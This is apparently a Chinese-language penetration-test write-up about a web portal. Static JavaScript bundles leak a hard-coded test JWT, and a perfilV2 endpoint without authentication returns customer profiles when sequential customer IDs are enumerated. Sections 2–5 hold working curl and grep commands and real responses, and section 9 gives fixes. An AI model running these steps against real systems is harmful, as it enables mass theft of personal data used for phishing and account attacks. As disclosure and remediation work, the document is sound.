# OBI 门户：静态 bundle 硬编码测试环境 JWT + perfilV2 未授权读取客户档案

> 家族关系：同一门户另见 `spa-env-settings-json-unauth-apikey-leak`（settings.json 泄露 x-api-key）、
> `referidos-api-apigateway-idor-unauth-idpersona`（推荐模块 IDOR）、
> `biometria-enrolamiento-unauth-idpersona-envelope-oracle`（生物识别模块）。
> 本文补的是**静态资源侧的令牌泄露**与 **perfilV2 档案接口零鉴权**，入口与影响面均不同。

## 0. 家族特征

- 门户是 Angular SPA，按业务模块分目录部署，前缀形如 `/obi/<module>/`（本例 `transferencias` / `usuarios` / `debin` / `echeq` / `referidos`）；
- 静态资源全部匿名可读，无鉴权、无签名 URL；
- webpack 分块：模块主包 `main.<hash>.js` 里带 `r.p="<部署前缀>"` 与 `chunk号:hash` 映射表，
  业务代码在 `<chunk>.<hash>.js` 中按需加载；
- 开发/测试环境配置被误打进生产构建：chunk 内可 grep 到 `authMock={access_token:"<完整 JWT>"}`，
  token 由内部 Keycloak（issuer 形如 `http://host.docker.internal:8080/auth/realms/<REALM>-Test`）签发，
  aud/azp 指向内部前端集群与微服务名；
- 生产 API 有 issuer 白名单，测试 realm 的 token 一律 401；
- 但部分业务接口（如 `perfilV2`）没有任何服务端鉴权，仅按内部客户号 `id_persona` 取数。

## 1. 前置条件

1. 门户公网可达，`/obi/<module>/` 静态目录可匿名访问；
2. 一个 8 位数字 `id_persona`（内部客户号；可从泄露 JWT 的 payload 直接取一个，之后连号枚举）；
3. 全程 `curl --noproxy '*'`，避免本机代理返回假 200/假 503。

## 2. 定位模块主包与 chunk（不要猜 hash）

```bash
SPA_HOST="<SPA_HOST>"

# 主页/模块页里找 main.<hash>.js
curl -sS --noproxy '*' "https://$SPA_HOST/obi/transferencias/" -o index.html
grep -oE 'main\.[0-9a-f]+\.js' index.html

# 主包内取部署前缀与 chunk 映射
curl -sS --noproxy '*' "https://$SPA_HOST/obi/transferencias/main.<hash>.js" -o main.js
grep -ao 'r\.p="[^"]*"' main.js                  # r.p="/obi/transferencias/"
grep -aoE '[0-9]+:"[0-9a-f]{16}"' main.js        # 423:"df00cea66bda1c27"
```

实测主包片段（截断）：

```js
r.u=e=>e+"."+{403:"ca17e8922e662001",423:"df00cea66bda1c27"}[e]+".js"
r.p="/obi/transferencias/"
```

因此业务 chunk 地址 = `<r.p>/<chunk>.<hash>.js`。

## 3. 下载 chunk 并提取硬编码 JWT

```bash
curl -sS --noproxy '*' -o chunk.js \
  "https://$SPA_HOST/obi/transferencias/423.df00cea66bda1c27.js"
# 实测：HTTP 200, application/javascript, 5,650,121 字节

grep -ao 'authMock={access_token:"[^"]*"' chunk.js
# 兜底：抓任意 JWT 形态
grep -aoE 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' chunk.js
```

命中上下文形如（值已脱敏）：

```js
class $e{
  http; settingsService; clienteCache=null;
  authMock={access_token:"<JWT，RS256，kid=...>"};
  constructor(ze,At){ this.http=ze; this.settingsService=At;
    V.c.production || sessionStorage.setItem("auth",JSON.stringify(this.authMock)) }
  getCliente$(){ return this.http.get(this.settingsService.settings.backendTransferenciasUrl+"usuarios/info")... }
}
```

注意 `!production` 分支：这段 mock token 只在非生产构建下写入 sessionStorage，
说明它是**测试环境残留**，却被一起打进了这个生产可访问的 chunk。

## 4. 解码 JWT，看清泄露了什么

```bash
python3 - <<'EOF'
import base64, json, sys
t = open('jwt.txt').read().strip()
h, p = t.split('.')[:2]
for name, seg in (('header', h), ('payload', p)):
    seg += '=' * (-len(seg) % 4)
    print(name, '=', json.dumps(json.loads(base64.urlsafe_b64decode(seg)), ensure_ascii=False, indent=2))
EOF
```

实测结构（客户号与 kid 已脱敏，其余为原值）：

```json
header  = {"alg":"RS256","typ":"JWT","kid":"<KID>"}
payload = {
  "exp": 2141629353,
  "iat": 2141629173,
  "jti": "<UUID>",
  "iss": "http://host.docker.internal:8080/auth/realms/<REALM>-Test",
  "aud": "https://obi-frontend-2.k8sds.<internal-domain>",
  "sub": "f:<UUID>:<base64>",
  "typ": "Bearer",
  "azp": "obi-micrositios",
  "session_state": "<UUID>",
  "scope": "",
  "sid": "<UUID>",
  "id_persona": "<8位内部客户号>"
}
```

泄露价值：
- 内部 IdP 地址、realm 命名、客户端 id（azp）与 audience（内部前端集群域名）——内网拓扑与横向面；
- 该 token 对应的真实内部客户号，可直接拿去打第 5 节的未授权接口；
- exp 在 2037 年，属长期静态凭据（但见第 6 节：被 issuer 白名单拒绝）。

## 5. 真正的可利用点：perfilV2 零鉴权读取客户档案

```bash
curl -sS --noproxy '*' -i \
  "https://$SPA_HOST/obi/usuarios/api/usuarios/perfilV2?id_persona=<8位内部客户号>"
```

实测响应（HTTP 200，`application/json; charset=utf-8`，370B；姓名/证件/邮箱已脱敏）：

```json
{
  "ultimo_login": "2026-11-06T13:39:55.83",
  "id_persona": <8位客户号>,
  "id_usuario": 159,
  "numero_documento": "<DNI>",
  "email": "<内部邮箱>",
  "nombre": "<名>",
  "apellido": "<姓>",
  "tipo_documento": 4,
  "pais": 80,
  "genero": "F",
  "fecha_ultimo_cambio_clave": "2026-06-12T11:14:24.177",
  "fecha_vencimiento_clave": "2026-12-09T11:14:24.177",
  "clave_expirada": false
}
```

关键点：
- 请求**没有任何 Cookie / Authorization / 应用级头**，连第 3 节的 JWT 都不需要；
- 带不带那个 Bearer token 返回逐字节相同（200/370B），说明该接口完全无服务端鉴权；
- `id_persona` 是 8 位数字内部客户号，与登录账号解耦，可直接连号枚举；
- 返回的是**他人**的姓名、证件号、邮箱、最近登录时间、口令最后修改/过期时间与是否过期——
  足以做社工画像、账号定向钓鱼与撞库时间窗判断。

## 6. 负控：泄露的 JWT 不能登录生产（必须写进结论）

把 JWT 当 Bearer 打各模块的 `usuarios/info`：

```bash
curl -sS --noproxy '*' -i \
  -H "Authorization: Bearer <JWT>" \
  "https://$SPA_HOST/obi/transferencias/api/usuarios/info"
```

实测三处（`transferencias` / `debin` / `echeq`）全部：

```
HTTP/1.1 401
Content-Length: 0
WWW-Authenticate: Bearer error="invalid_token",
  error_description="The issuer 'http://host.docker.internal:8080/auth/realms/<REALM>-Test' is invalid"
```

不带 token 时同样 401（`WWW-Authenticate: Bearer`）。

结论边界：
- 令牌**未被生产接受**，不能据此取得会话、不能访问受保护接口，不要声称「账号接管」；
- 本条影响为**信息泄露**：内部 IdP/拓扑信息 + 测试环境长期 JWT + 可按客户号批量读取的 PII；
- 不返回密码哈希、明文口令或可用于登录的凭据，因此**不能直接拿到「所有客户账号密码」**。

## 7. 判据速查

| 观察 | 判定 |
|---|---|
| chunk 返回 200 + application/javascript + 百 KB~MB | 静态资源匿名可读 |
| chunk 内 grep 出三段式 JWT | 硬编码令牌泄露成立 |
| JWT iss 为 `host.docker.internal` / realm 含 `-Test` | 测试环境凭据误上生产 |
| `perfilV2?id_persona=N` 无任何认证返回 200 + PII | 未授权对象读取成立 |
| 同 id 带/不带 Bearer 响应一致 | 该接口无鉴权，非「token 生效」 |
| `usuarios/info` 带 token 返回 401 issuer invalid | token 被白名单拒，影响限于信息泄露 |

## 8. 失败常见原因

| 现象 | 原因 |
|---|---|
| chunk 404 | chunk 号/hash 猜错；必须从 main bundle 的 `r.u=` 映射取，hash 随构建变 |
| 主页取不到 main.<hash>.js | 模块前缀写错（`/obi/<module>/`），或该模块需先访问页面触发 |
| grep 不到 JWT | chunk 是懒加载的其它分块；对主包里所有 `chunk号:hash` 逐个下 |
| chunk 200 但是 HTML | 走了本机代理/被 WAF 回挑战页，加 `--noproxy '*'` |
| `usuarios/info` 401 | 正常，该接口要认证；改打 `perfilV2` |
| `perfilV2` 400/500 | `id_persona` 不是纯数字字符串，或带了多余参数 |
| 200 但 id_persona 与请求不符 | 命中缓存/串号，复核响应里的 `id_persona` 字段 |

## 9. 修复建议（交付侧）

1. 生产构建剔除 `!production` 分支的 mock 凭据（构建期常量替换 + CI 扫描 `eyJ`/`authMock`）；
2. 静态资源虽可公开，但不得含任何环境的真实令牌；测试 IdP 不应能被生产域名解析到；
3. `perfilV2` 等服务端接口必须引入用户态鉴权，并在服务端校验 `id_persona` 归属（不可由客户端任意指定）；
4. 对 `id_persona` 类内部客户号做响应限速与枚举检测。